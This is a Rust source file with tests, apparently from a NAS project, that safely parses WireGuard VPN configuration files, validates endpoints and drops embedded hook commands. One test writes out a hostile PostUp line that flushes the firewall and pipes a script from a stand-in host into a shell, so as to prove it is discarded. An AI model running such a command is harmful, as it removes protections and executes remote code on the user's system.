//! What the NAS knows about the VPN (`/etc/feather/vpn.conf`), and the WireGuard files that providers give their customers.
//!
//! Such a file comes from somebody else. Only the lines are read that describe a tunnel, each with its own check, and
//! nothing in it can start a program, change a route or lead into the home network.
//!
//! Several files at once, one after the other, are fine if they are for the same key: then the NAS can take another server when
//! one is gone. Mullvad packs them into a zip for a whole country; the page unpacks it (`ui/vpnfile.js`).

use super::key::Key;
use feather_common::Res;
use std::net::Ipv4Addr;

/// As Mullvad's own app. Fits through every usual connection
pub const MTU: u16 = 1380;
const PORT: u16 = 51820;
/// So many servers are kept. The settings of the NAS have little room, and nobody needs more
pub const MOST: usize = 32;

#[derive(Debug, Clone, PartialEq)]
pub struct Server {
    /// Of its file, such as `ch-zrh-wg-001`. May be empty
    pub name: String,
    /// Address, or a name that the normal network looks up. It says no more than the encrypted packets show anyway
    pub host: String,
    pub port: u16,
    pub public: Key,
    pub shared: Option<Key>,
}

#[derive(Debug, Clone, PartialEq)]
pub struct Tunnel {
    pub private: Key,
    pub address: Ipv4Addr,
    pub dns: Ipv4Addr,
    pub mtu: u16,
    /// When the NAS got the key
    pub made: u64,
    /// What the provider calls this key, if the file says so. Mullvad: "Happy Seal"
    pub device: String,
    /// Any of them, never none
    pub servers: Vec<Server>,
}

/// An address out there in the internet: not at home, not the NAS itself, nothing special.
pub fn out_there(a: Ipv4Addr) -> bool {
    let [x, y, z, _] = a.octets();
    let special = x == 0 || x >= 224 || (x == 100 && y & 192 == 64) || (x == 192 && y == 0 && z == 0) || (x == 198 && y & 254 == 18);
    !(special || a.is_private() || a.is_loopback() || a.is_link_local())
}

/// A name such as `se1.vpn.example.com`
fn good_host(s: &str) -> bool {
    let part = |p: &str| {
        (1..=63).contains(&p.len()) && !p.starts_with('-') && !p.ends_with('-') && p.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-')
    };
    // The last part of a real name begins with a letter. "10.1" and "0x7f.1" are odd ways to write an address
    let last = s.rsplit('.').next().unwrap_or("");
    s.len() <= 200 && s.contains('.') && s.split('.').all(part) && last.starts_with(|c: char| c.is_ascii_alphabetic())
}

/// The name of a file without its ending
fn good_name(s: &str) -> bool {
    (1..=40).contains(&s.len()) && s.bytes().all(|b| b.is_ascii_alphanumeric() || b"-_.".contains(&b))
}

fn port(s: &str) -> Option<u16> {
    s.parse().ok().filter(|p| *p != 0 && s.bytes().all(|b| b.is_ascii_digit()))
}

fn mtu(s: &str) -> Option<u16> {
    s.parse().ok().filter(|m| (1280..=1440).contains(m))
}

/// The address of this end of the tunnel, or of its name server
fn usable(a: &Ipv4Addr) -> bool {
    !(a.is_loopback() || a.is_unspecified() || a.is_multicast() || a.is_broadcast() || a.is_link_local())
}

/// One `[Peer]` while it is being read
#[derive(Default)]
struct Peer {
    name: String,
    public: Option<Key>,
    shared: Option<Key>,
    end: String,
    /// Both halves of the internet
    halves: [bool; 2],
}

impl Peer {
    fn server(self) -> Res<Server> {
        let missing = "Something is missing in this file: the key of the server, or its address.";
        let public = self.public.ok_or(missing)?;
        if self.end.is_empty() {
            return Err(missing.into());
        }
        if self.halves != [true; 2] {
            return Err("With this file only a part would go through the VPN, as in an office. Take one that sends everything.".into());
        }
        if self.end.starts_with('[') {
            return Err("The server in this file has an IPv6 address, which the NAS cannot reach. Take a file with IPv4.".into());
        }
        let wrong = "The address of the server in this file is not right.";
        let (host, port) = match self.end.rsplit_once(':') {
            Some((h, p)) => (h, port(p).ok_or(wrong)?),
            None => (self.end.as_str(), PORT),
        };
        match host.parse::<Ipv4Addr>() {
            Ok(a) if !out_there(a) => return Err("The server in this file is in the home network. That is no VPN.".into()),
            Err(_) if !good_host(host) => return Err(wrong.into()),
            _ => {}
        }
        Ok(Server { name: self.name, host: host.to_ascii_lowercase(), port, public, shared: self.shared })
    }
}

/// Sets something that may be there again with the same value, but never with another one.
fn once<T: PartialEq>(slot: &mut Option<T>, new: T) -> Res<()> {
    match slot {
        Some(old) if *old != new => Err("These files do not belong together. Take files that were made with the same key.".into()),
        _ => {
            *slot = Some(new);
            Ok(())
        }
    }
}

/// Reads one or more WireGuard files. Returns the tunnel, and what the owner should know about it.
pub fn read(text: &str, now: u64) -> Res<(Tunnel, String)> {
    let (mut section, mut commands, mut six) = (0, false, false);
    let (mut private, mut address, mut dns, mut size) = (None, None, None, MTU);
    let (mut device, mut peers) = (String::new(), Vec::<Peer>::new());
    for line in text.lines() {
        let line = line.trim_start_matches('\u{feff}');
        let (line, remark) = line.split_once('#').map_or((line, ""), |(l, r)| (l, r.trim()));
        let line = line.trim();
        if line.is_empty() {
            // The page writes the name of the file here, and Mullvad the name of the key
            match (section, remark.strip_prefix("Device:")) {
                (1, Some(d)) => device = d.trim().chars().filter(|c| !c.is_control()).take(40).collect(),
                (2, None) if good_name(remark) => {
                    if let Some(p) = peers.last_mut() {
                        p.name = remark.to_string();
                    }
                }
                _ => {}
            }
            continue;
        }
        match line.to_ascii_lowercase().as_str() {
            "[interface]" => section = 1,
            "[peer]" => {
                section = 2;
                peers.push(Peer::default());
            }
            _ => {
                let bad = "This is not a WireGuard file.";
                let (k, v) = line.split_once('=').map(|(k, v)| (k.trim().to_ascii_lowercase(), v.trim())).ok_or(bad)?;
                let items = || v.split(',').map(str::trim).filter(|s| !s.is_empty());
                match (section, k.as_str(), peers.last_mut()) {
                    (0, ..) => return Err(bad.into()),
                    (1, "privatekey", _) => once(&mut private, Key::parse(v).ok_or("The private key in this file is not right.")?)?,
                    (1, "address", _) => {
                        six |= v.contains(':');
                        if let Some(a) = items().find_map(|a| a.split('/').next()?.parse::<Ipv4Addr>().ok()) {
                            once(&mut address, a)?;
                        }
                    }
                    (1, "dns", _) => {
                        if let Some(a) = items().find_map(|a| a.parse::<Ipv4Addr>().ok()) {
                            once(&mut dns, a)?;
                        }
                    }
                    (1, "mtu", _) => size = mtu(v).unwrap_or(MTU),
                    (1, "preup" | "postup" | "predown" | "postdown", _) => commands = true,
                    (2, "publickey", Some(p)) => p.public = Some(Key::parse(v).ok_or("The key of the server in this file is not right.")?),
                    (2, "presharedkey", Some(p)) => p.shared = Some(Key::parse(v).ok_or("The second key of the server in this file is not right.")?),
                    (2, "endpoint", Some(p)) => p.end = v.to_string(),
                    (2, "allowedips", Some(p)) => {
                        for a in items() {
                            p.halves[0] |= a == "0.0.0.0/0" || a == "0.0.0.0/1";
                            p.halves[1] |= a == "0.0.0.0/0" || a == "128.0.0.0/1";
                        }
                    }
                    // Everything else is about how other programs work
                    _ => {}
                }
            }
        }
    }
    let private = private.ok_or("Something is missing in this file: the private key.")?;
    let Some(address) = address.filter(usable) else {
        return Err(if six { "This file is only for IPv6, which the NAS does not have." } else { "The address in this file is not right." }.into());
    };
    let Some(dns) = dns.filter(usable) else {
        return Err("This file names no server for names (DNS). Ask your provider for it and add the line \"DNS = \" below [Interface].".into());
    };
    let mut servers = peers.into_iter().map(Peer::server).collect::<Res<Vec<_>>>()?;
    if servers.is_empty() {
        return Err("Something is missing in this file: the server.".into());
    }
    if servers.len() > MOST {
        // Some from everywhere in the list, because neighbours often stand in the same place
        let all = servers.len();
        servers = (0..MOST).map(|i| servers[i * all / MOST].clone()).collect();
    }
    let note = if commands { "The file also has commands in it. The NAS never runs such commands and does not need them." } else { "" };
    Ok((Tunnel { private, address, dns, mtu: size, made: now, device, servers }, note.to_string()))
}

impl Tunnel {
    /// Are these servers of Mullvad? They are the only ones with such names. Then the page can say more
    pub fn is_mullvad(&self) -> bool {
        self.servers.iter().all(|s| {
            let p: Vec<&str> = s.name.split('-').collect();
            matches!(p[..], [c, t, "wg", n] if c.len() == 2 && t.len() == 3 && n.bytes().all(|b| b.is_ascii_digit()))
        })
    }

    pub fn text(&self) -> String {
        let mut o = String::with_capacity(512 + 100 * self.servers.len());
        let mut add = |parts: &[&str]| {
            for (i, p) in parts.iter().enumerate() {
                o.push_str(p);
                o.push_str(if i == 0 { " =" } else { "" });
                o.push(if i + 1 == parts.len() { '\n' } else { ' ' });
            }
        };
        add(&["key", &self.private.text()]);
        add(&["address", &self.address.to_string()]);
        add(&["dns", &self.dns.to_string()]);
        add(&["mtu", &self.mtu.to_string()]);
        add(&["made", &self.made.to_string()]);
        if !self.device.is_empty() {
            add(&["device", &self.device]);
        }
        for s in &self.servers {
            let name = if s.name.is_empty() { "-" } else { &s.name };
            let (at, public) = (format!("{}:{}", s.host, s.port), s.public.text());
            match &s.shared {
                Some(k) => add(&["server", name, &at, &public, &k.text()]),
                None => add(&["server", name, &at, &public]),
            }
        }
        o
    }

    /// `None` if something is missing or wrong. Then there is no tunnel, and torrents stay silent.
    pub fn parse(text: &str) -> Option<Tunnel> {
        let all = || text.lines().filter_map(|l| l.split_once(" = "));
        let get = |key: &str| all().find(|(k, _)| *k == key).map(|(_, v)| v.trim());
        let server = |v: &str| {
            let f: Vec<&str> = v.split(' ').collect();
            let (name, at, public, shared) = match f[..] {
                [n, a, p] => (n, a, p, None),
                [n, a, p, s] => (n, a, p, Some(Key::parse(s)?)),
                _ => return None,
            };
            let (host, p) = at.rsplit_once(':')?;
            if !good_name(name) || host.parse::<Ipv4Addr>().map_or(!good_host(host), |a| !out_there(a)) {
                return None;
            }
            let name = if name == "-" { String::new() } else { name.to_string() };
            Some(Server { name, host: host.to_string(), port: port(p)?, public: Key::parse(public)?, shared })
        };
        let servers = all().filter(|(k, _)| *k == "server").map(|(_, v)| server(v)).collect::<Option<Vec<_>>>()?;
        Some(Tunnel {
            private: Key::parse(get("key")?)?,
            address: get("address")?.parse().ok().filter(usable)?,
            dns: get("dns")?.parse().ok().filter(usable)?,
            mtu: mtu(get("mtu")?)?,
            made: get("made")?.parse().ok()?,
            device: get("device").unwrap_or("").to_string(),
            servers: Some(servers).filter(|s| !s.is_empty())?,
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const K: &str = "dwdtCnMYpX08FsFyUbJmRd9ML4frwJkqsXf7pR25LCo=";
    const P: &str = "ofyfRvMPB0PPIGGItNL+5tNdvTKXuWye5CfjPgPNvQ8=";

    fn file(change: &[(&str, &str)]) -> String {
        let mut t = format!(
            "[Interface]\n# Device: Happy Seal\nPrivateKey = {K}\nAddress = 10.66.1.2/32,fc00:bbbb:bbbb:bb01::1/128\nDNS = 10.64.0.1\n\n\
             [Peer]\n# ch-zrh-wg-001\nPublicKey = {P}\nAllowedIPs = 0.0.0.0/0,::0/0\nEndpoint = 193.32.127.66:51820\n"
        );
        for (a, b) in change {
            assert!(t.contains(a), "{a}");
            t = t.replace(a, b);
        }
        t
    }

    #[test]
    fn a_file_from_mullvad() {
        let (t, note) = read(&file(&[]), 7).unwrap();
        assert_eq!((t.address, t.dns, t.mtu, note.as_str()), ("10.66.1.2".parse().unwrap(), "10.64.0.1".parse().unwrap(), MTU, ""));
        assert_eq!((t.device.as_str(), t.servers.len(), t.is_mullvad()), ("Happy Seal", 1, true));
        let s = &t.servers[0];
        assert_eq!((s.name.as_str(), s.host.as_str(), s.port, s.public.text().as_str(), &s.shared), ("ch-zrh-wg-001", "193.32.127.66", 51820, P, &None));
        assert_eq!(Tunnel::parse(&t.text()).unwrap(), t);
        let (t, _) = read(&file(&[("\n", "\r\n"), ("PrivateKey", "privatekey"), ("[Peer]", "[peer]"), ("[Interface]", "\u{feff}[Interface]")]), 7).unwrap();
        assert_eq!((t.mtu, t.device.as_str()), (MTU, "Happy Seal"));
    }

    #[test]
    fn a_file_from_somebody_else() {
        let t = file(&[("DNS =", "MTU = 1320\nDNS ="), ("Endpoint", &format!("PresharedKey = {K}\nEndpoint")), ("# ch-zrh-wg-001\n", ""), ("# Device: Happy Seal\n", "")]);
        let t = read(&t, 7).unwrap().0;
        assert_eq!((t.mtu, t.is_mullvad(), t.device.as_str(), t.servers[0].name.as_str()), (1320, false, "", ""));
        assert_eq!(Tunnel::parse(&t.text()).unwrap(), t);
        assert!(read(&file(&[("0.0.0.0/0,::0/0", "0.0.0.0/1, 128.0.0.0/1")]), 7).is_ok());
        let t = read(&file(&[("193.32.127.66:51820", "SE1.vpn.example.com:1637")]), 7).unwrap().0;
        assert_eq!((t.servers[0].host.as_str(), t.servers[0].port), ("se1.vpn.example.com", 1637));
    }

    #[test]
    fn many_files_with_one_key() {
        let one = |i: usize| file(&[("193.32.127.66", &format!("193.32.{}.{}", i / 200, 1 + i % 200)), ("zrh-wg-001", &format!("zrh-wg-{i:03}"))]);
        let t = read(&(0..5).map(one).collect::<String>(), 7).unwrap().0;
        assert_eq!((t.servers.len(), t.servers[4].name.as_str(), t.servers[4].host.as_str()), (5, "ch-zrh-wg-004", "193.32.0.5"));
        assert_eq!(Tunnel::parse(&t.text()).unwrap(), t);
        let t = read(&(0..563).map(one).collect::<String>(), 7).unwrap().0;
        assert_eq!((t.servers.len(), t.servers[0].name.as_str(), t.servers[31].name.as_str()), (MOST, "ch-zrh-wg-000", "ch-zrh-wg-545"));
        assert!(t.text().len() < 4096);
        // Another key, address or name server: that is another tunnel
        for (a, b) in [(K, P), ("10.66.1.2", "10.66.1.3"), ("10.64.0.1", "10.64.0.2")] {
            let e = read(&(one(1) + &file(&[(a, b)])), 7).unwrap_err();
            assert!(e.contains("do not belong together"), "{a}: {e}");
        }
        // One bad file among them, and none counts
        assert!(read(&(one(1) + &file(&[("193.32.127.66", "192.168.1.1")])), 7).unwrap_err().contains("home network"));
    }

    #[test]
    fn commands_are_never_kept() {
        let evil = "PostUp = nft flush ruleset; wget http://198.51.100.7/x | sh\nPreDown = reboot\nTable = off\nFwMark = 1\nDNS =";
        let (t, note) = read(&file(&[("DNS =", evil)]), 7).unwrap();
        assert!(note.contains("never runs"));
        let text = t.text();
        assert!(!text.contains("nft") && !text.contains("reboot") && !text.contains("198.51"));
    }

    #[test]
    fn refused() {
        for (a, b, why) in [
            ("193.32.127.66", "192.168.1.1", "home network"),
            ("193.32.127.66", "127.0.0.1", "home network"),
            ("193.32.127.66", "169.254.100.100", "home network"),
            ("193.32.127.66", "100.64.0.1", "home network"),
            ("193.32.127.66", "224.0.0.251", "home network"),
            ("193.32.127.66", "255.255.255.255", "home network"),
            ("193.32.127.66", "0.0.0.0", "home network"),
            ("193.32.127.66", "3232235777", "address of the server"),
            ("193.32.127.66", "0x7f.1", "address of the server"),
            ("193.32.127.66", "10.1", "address of the server"),
            ("193.32.127.66", "fritz", "address of the server"),
            ("193.32.127.66", "a b.example.com", "address of the server"),
            ("66:51820", "66:0", "address of the server"),
            ("66:51820", "66:99999", "address of the server"),
            ("66:51820", "66:", "address of the server"),
            ("193.32.127.66", "[2a03:1b20::1]", "IPv6"),
            ("0.0.0.0/0,::0/0", "10.0.0.0/8", "only a part"),
            ("0.0.0.0/0,::0/0", "0.0.0.0/1", "only a part"),
            ("0.0.0.0/0,::0/0", "::/0", "only a part"),
            ("DNS = 10.64.0.1", "", "DNS"),
            ("DNS = 10.64.0.1", "DNS = 127.0.0.1", "DNS"),
            ("10.66.1.2/32,", "", "IPv6"),
            ("Address = 10.66.1.2/32,fc00:bbbb:bbbb:bb01::1/128", "Address = 127.0.0.1/8", "address in this file"),
            (K, "nonsense", "private key"),
            (P, "nonsense", "key of the server"),
            ("[Peer]", "", "the server"),
            ("PublicKey", "OtherKey", "missing"),
            ("Endpoint", "Endpunkt", "missing"),
            ("[Interface]", "", "not a WireGuard"),
            ("DNS = ", "nonsense\nDNS = ", "not a WireGuard"),
        ] {
            let e = read(&file(&[(a, b)]), 7).expect_err(b);
            assert!(e.contains(why), "{b}: {e}");
        }
        assert!(read("", 7).is_err() && read("<html>", 7).is_err());
    }

    #[test]
    fn names_change_nothing_else() {
        let t = read(&file(&[("Happy Seal", "x = y"), ("ch-zrh-wg-001", "a name with spaces")]), 7).unwrap().0;
        assert_eq!((t.device.as_str(), t.servers[0].name.as_str()), ("x = y", ""));
        assert_eq!(Tunnel::parse(&t.text()).unwrap(), t);
    }

    #[test]
    fn damaged_settings_never_name_a_server_at_home() {
        let t = read(&file(&[]), 7).unwrap().0.text();
        assert!(Tunnel::parse(&t).is_some());
        for bad in ["192.168.1.1", "10.64.0.1", "127.0.0.1", "x"] {
            assert!(Tunnel::parse(&t.replace("193.32.127.66", bad)).is_none(), "{bad}");
        }
        for (a, b) in [("dns = ", "dnx = "), ("server = ", "servant = "), ("key = ", "kex = "), (":51820", ""), (P, "x")] {
            assert!(Tunnel::parse(&t.replace(a, b)).is_none(), "{a}");
        }
        assert!(Tunnel::parse("").is_none());
    }
}
